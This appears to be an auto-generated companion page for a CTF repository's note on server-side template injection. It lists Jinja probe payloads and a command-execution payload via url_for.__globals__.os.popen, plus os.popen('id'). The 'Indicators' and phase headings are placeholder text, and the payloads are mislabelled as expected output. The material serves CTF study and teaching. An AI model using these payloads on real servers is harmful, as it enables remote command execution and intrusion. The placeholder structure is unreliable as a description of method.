# templateInjection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D3269E3D3B49AAC9`
> Repository: thezakman/CTF-Heaven
> Original path: Attacks/templateInjection.md
> Source: https://github.com/thezakman/CTF-Heaven/blob/c745137481e79cb59b193fe95865d50a70957975/Attacks/templateInjection.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF Heaven
**Difficulty:** 

## Description

Refs: https://portswigger.net/blog/server-side-template-injection

## Concept

Refs: https://portswigger.net/blog/server-side-template-injection

## Objective

Reproduce the documented solution for templateInjection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** {{7*7}}
{{333*2}}
{{url_for.__globals__.os.popen('ls').read()}}

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** os.popen('id').read()

## Source

- Repository: `thezakman/CTF-Heaven`
- Path: `Attacks/templateInjection.md`
- Commit: `c745137481e79cb59b193fe95865d50a70957975`
- URL: https://github.com/thezakman/CTF-Heaven/blob/c745137481e79cb59b193fe95865d50a70957975/Attacks/templateInjection.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
